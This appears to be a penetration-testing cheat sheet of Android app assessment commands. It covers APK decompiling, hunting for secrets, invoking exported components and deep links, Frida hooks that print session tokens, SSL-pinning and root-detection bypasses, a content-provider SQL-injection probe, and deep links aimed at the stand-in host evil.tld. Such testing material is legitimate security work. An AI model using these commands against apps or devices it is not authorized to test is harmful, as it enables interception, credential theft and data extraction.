---
title: Android App Security
description: >-
  Android assessment commands for inspecting APKs, exposed components, deep
  links, runtime behavior, transport controls, and local application data.
icon: apple-whole
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Android App Security

## Android App Security — Cheat Sheet

{% hint style="info" %}
**What is Android App Security?**

Android application security examines how an APK exposes data and functionality through its manifest, components, network configuration, runtime code, and device storage.
{% endhint %}

<details open>

<summary>APK Acquisition & Unpacking</summary>

{% code title="Locate the installed APK path" overflow="wrap" %}
```bash
adb shell pm path com.target.app
```
{% endcode %}

{% code title="Copy an APK from a device" overflow="wrap" %}
```bash
adb pull /data/app/~~xQ../com.target.app-1/base.apk ./base.apk
```
{% endcode %}

{% code title="Decode resources and the manifest with apktool" overflow="wrap" %}
```bash
apktool d base.apk -o out/
```
{% endcode %}

{% code title="Rebuild a modified apktool project" overflow="wrap" %}
```bash
apktool b out/ -o patched.apk
```
{% endcode %}

{% code title="Decompile Java and Kotlin code with jadx" overflow="wrap" %}
```bash
jadx -d jadx-out/ base.apk   # or: jadx-gui base.apk
```
{% endcode %}

{% code title="Extract native libraries from an APK" overflow="wrap" %}
```bash
unzip -o base.apk -d unzipped/ && ls unzipped/lib/
```
{% endcode %}

{% code title="Convert DEX bytecode to a JAR" overflow="wrap" %}
```bash
d2j-dex2jar.sh classes.dex -o app.jar
```
{% endcode %}

</details>

<details open>

<summary>Manifest, Configuration & Secrets</summary>

{% code title="Find exported Android components" overflow="wrap" %}
```bash
grep -nE 'android:exported="true"' out/AndroidManifest.xml
```
{% endcode %}

{% code title="Check high-risk manifest settings" overflow="wrap" %}
```bash
grep -nE 'android:debuggable="true"|usesCleartextTraffic="true"|allowBackup="true"' out/AndroidManifest.xml
```
{% endcode %}

{% code title="Search decoded source for embedded credentials" overflow="wrap" %}
```bash
grep -rniE 'api[_-]?key|secret|password|token|bearer|aws_|AIza' jadx-out/ unzipped/res/
```
{% endcode %}

{% code title="Run apkleaks against an APK" overflow="wrap" %}
```bash
apkleaks -f base.apk
```
{% endcode %}

{% code title="Inspect the network security configuration" overflow="wrap" %}
```bash
grep -rn 'network_security_config' out/AndroidManifest.xml && cat out/res/xml/network_security_config.xml
```
{% endcode %}

{% code title="Locate Firebase endpoints in decoded files" overflow="wrap" %}
```bash
grep -rniE 'firebaseio\.com|firebasedatabase\.app' jadx-out/ unzipped/
```
{% endcode %}

{% code title="Scan source with mobile-focused Semgrep rules" overflow="wrap" %}
```bash
semgrep --config p/mobsfscan jadx-out/   # or run mobsf on the APK
```
{% endcode %}

</details>

<details open>

<summary>Components, Intents & Content Providers</summary>

{% code title="Launch a named activity" overflow="wrap" %}
```bash
adb shell am start -n com.target.app/.AdminActivity
```
{% endcode %}

{% code title="Pass a URL extra to an activity" overflow="wrap" %}
```bash
adb shell am start -n com.target.app/.WebActivity --es url 'https://evil.tld'
```
{% endcode %}

{% code title="Send an application broadcast with an extra" overflow="wrap" %}
```bash
adb shell am broadcast -a com.target.app.ACTION_SYNC --es token AAA
```
{% endcode %}

{% code title="Query an exported content provider" overflow="wrap" %}
```bash
adb shell content query --uri content://com.target.app.provider/users
```
{% endcode %}

{% code title="Probe a provider selection clause" overflow="wrap" %}
```bash
adb shell content query --uri content://com.target.app.provider/users --where "id='1' OR '1'='1'"
```
{% endcode %}

{% code title="Enumerate application activities with Drozer" overflow="wrap" %}
```text
drozer console connect  then: run app.activity.info -a com.target.app
```
{% endcode %}

{% code title="Read application preferences through run-as" overflow="wrap" %}
```bash
adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/*.xml
```
{% endcode %}

</details>

<details open>

<summary>Deep Links & App Links</summary>

{% code title="List registered deep-link intent filters" overflow="wrap" %}
```bash
adb shell dumpsys package com.target.app | grep -A3 -iE 'Schemes|Authorities|android.intent.action.VIEW'
```
{% endcode %}

{% code title="Open a custom-scheme URI" overflow="wrap" %}
```bash
adb shell am start -W -a android.intent.action.VIEW -d 'targetapp://reset?token=ATTACKER'
```
{% endcode %}

{% code title="Open an HTTPS App Link" overflow="wrap" %}
```bash
adb shell am start -a android.intent.action.VIEW -d 'https://target.com/pay?amount=1'
```
{% endcode %}

{% code title="Retrieve Android App Links association data" overflow="wrap" %}
```bash
curl -s https://target.com/.well-known/assetlinks.json | jq .
```
{% endcode %}

{% code title="Test a deep link that passes a WebView URL" overflow="wrap" %}
```bash
adb shell am start -a android.intent.action.VIEW -d 'targetapp://webview?url=https://evil.tld/x.html'
```
{% endcode %}

</details>

<details open>

<summary>Frida Runtime Instrumentation</summary>

{% code title="List applications visible to Frida" overflow="wrap" %}
```bash
frida-ps -Uai   # list installed/running apps on the USB device
```
{% endcode %}

{% code title="Spawn an app with a Frida script" overflow="wrap" %}
```bash
frida -U -f com.target.app -l hook.js --no-pause
```
{% endcode %}

{% code title="Hook a Java encryption method" overflow="wrap" %}
```javascript
Java.perform(function(){ var c=Java.use('com.target.app.Crypto'); c.encrypt.implementation=function(s){ console.log('[+] enc input:',s); return this.encrypt(s); }; });
```
{% endcode %}

{% code title="Inspect live Java objects with Frida" overflow="wrap" %}
```javascript
Java.choose('com.target.app.Session', { onMatch:function(o){ console.log('token=', o.token.value); }, onComplete:function(){} });
```
{% endcode %}

{% code title="Attach a root-detection bypass script" overflow="wrap" %}
```bash
frida -U -n com.target.app --runtime=v8 -l rootbypass.js
```
{% endcode %}

{% code title="Watch a class through Objection" overflow="wrap" %}
```text
objection -g com.target.app explore  then: android hooking watch class com.target.app.Login
```
{% endcode %}

{% code title="List Android keystore entries from Objection" overflow="wrap" %}
```text
android keystore list   (inside objection)
```
{% endcode %}

</details>

<details open>

<summary>Transport Security</summary>

{% code title="Run a multi-library pinning bypass script" overflow="wrap" %}
```bash
frida -U -f com.target.app -l frida-multiple-unpinning.js --no-pause
```
{% endcode %}

{% code title="Disable SSL pinning from Objection" overflow="wrap" %}
```text
objection -g com.target.app explore  then: android sslpinning disable
```
{% endcode %}

{% code title="Install a proxy CA certificate on a test device" overflow="wrap" %}
```bash
openssl x509 -inform DER -in burp.der -out burp.pem  && hash=$(openssl x509 -inform PEM -subject_hash_old -in burp.pem | head -1) && adb push burp.pem /system/etc/security/cacerts/$hash.0
```
{% endcode %}

{% code title="Bypass OkHttp CertificatePinner checks" overflow="wrap" %}
```javascript
Java.use('okhttp3.CertificatePinner').check.overload('java.lang.String','java.util.List').implementation=function(){ return; };
```
{% endcode %}

{% code title="Set a device-wide HTTP proxy" overflow="wrap" %}
```bash
adb shell settings put global http_proxy 192.168.1.50:8080   # or use Wi-Fi proxy / adb reverse tcp:8080 tcp:8080
```
{% endcode %}

</details>

<details open>

<summary>Local Data, Keystore & Cryptography</summary>

{% code title="Dump an app SQLite database through run-as" overflow="wrap" %}
```bash
adb shell run-as com.target.app sqlite3 databases/app.db '.tables' '.dump'
```
{% endcode %}

{% code title="Create and unpack a legacy ADB backup" overflow="wrap" %}
```bash
adb backup -f data.ab com.target.app && dd if=data.ab bs=1 skip=24 | zlib-flate -uncompress | tar xvf -
```
{% endcode %}

{% code title="Hook key construction and cipher operations" overflow="wrap" %}
```text
Hook javax.crypto.spec.SecretKeySpec.$init and Cipher.doFinal with Frida
```
{% endcode %}

{% code title="Review keystore authentication requirements" overflow="wrap" %}
```text
Check KeyGenParameterSpec: setUserAuthenticationRequired / setInvalidatedByBiometricEnrollment
```
{% endcode %}

{% code title="Inspect APK signing certificates" overflow="wrap" %}
```bash
keytool -list -printcert -jarfile base.apk   # or: apksigner verify --print-certs base.apk
```
{% endcode %}

{% code title="Find external or world-readable storage use" overflow="wrap" %}
```bash
grep -rniE 'MODE_WORLD_READABLE|MODE_WORLD_WRITEABLE|getExternalFilesDir|getExternalStorage' jadx-out/
```
{% endcode %}

{% code title="Review encrypted versus plain shared preferences" overflow="wrap" %}
```text
Inspect EncryptedSharedPreferences / Jetpack Security usage vs. plain getSharedPreferences
```
{% endcode %}

</details>
